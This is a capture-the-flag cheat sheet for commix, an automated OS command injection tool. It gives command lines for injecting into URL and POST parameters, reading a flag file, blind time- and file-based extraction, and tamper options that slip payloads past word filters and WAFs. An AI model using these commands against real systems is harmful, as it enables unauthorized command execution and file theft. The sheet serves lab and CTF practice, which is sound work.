# commix

Automated OS command injection: finds the separator that works, handles blind (time/file) cases
and runs your command. Think "sqlmap for command injection".

```bash
sudo apt install commix                      # or: git clone https://github.com/commixproject/commix && python commix/commix.py
```

## Point it at the input
Same idea as sqlmap: send exactly the request the browser sends, mark the input.

| The input is… | Command |
|---|---|
| a URL parameter | `commix -u "$T/ping?host=127.0.0.1" -p host --batch` |
| a POST form field | `commix -u "$T/ping" --data "host=127.0.0.1" -p host --batch` |
| exactly here (marker) | `commix -u "$T/ping" --data "host=INJECT_HERE" --batch` |
| needs login | add `--cookie "session=<cookie>"` |
| anything complicated | save the request from Burp to a file: `commix -r req.txt --batch` |

## Read the flag
```bash
commix -u "$T/ping" --data "host=127.0.0.1" -p host --batch --os-cmd "cat /flag/flag"
commix -u "$T/ping" --data "host=127.0.0.1" -p host --batch --file-read /flag/flag
```
Without `--os-cmd` it drops into a pseudo-shell (`commix(os_shell) >`): type `cat /flag/flag`.

## Blind (output not shown)
`--technique` picks the method: `c` classic (output shown), `e` eval-based (PHP/Python eval),
`t` **time-based** (yes/no by `sleep`, char by char), `f` **file-based** (writes output into the
web root, then fetches it).
```bash
commix -u "$T/ping" --data "host=127.0.0.1" -p host --batch --technique=t --os-cmd "cat /flag/flag"
commix -u "$T/ping" --data "host=127.0.0.1" -p host --batch --technique=f --web-root /app/static/
```

## Filters / WAF
```bash
commix --list-tampers                                     # all tamper scripts
commix -u ... --batch --tamper=space2ifs                  # space → ${IFS}
commix -u ... --batch --tamper=singlequotes,backslashes   # c'a't / c\at against word filters
commix -u ... --batch --prefix "127.0.0.1" --suffix ""    # help it with the context
commix -u ... --batch --level 3                           # more payloads (slower)
```
commix doesn't do HTTP parameter pollution or double-encoding: for those use curl by hand
([cmdi-waf-evasion](../05-injection/cmdi-waf-evasion.md)).

Its payload list is also a wordlist for Burp Intruder / ffuf:
`wordlists/fuzz/command-injection-commix.txt` (huge), `wordlists/fuzz/cmdi-quick.txt` (short).

Manual is usually faster on these challenges: [cmdi](../05-injection/cmdi.md).
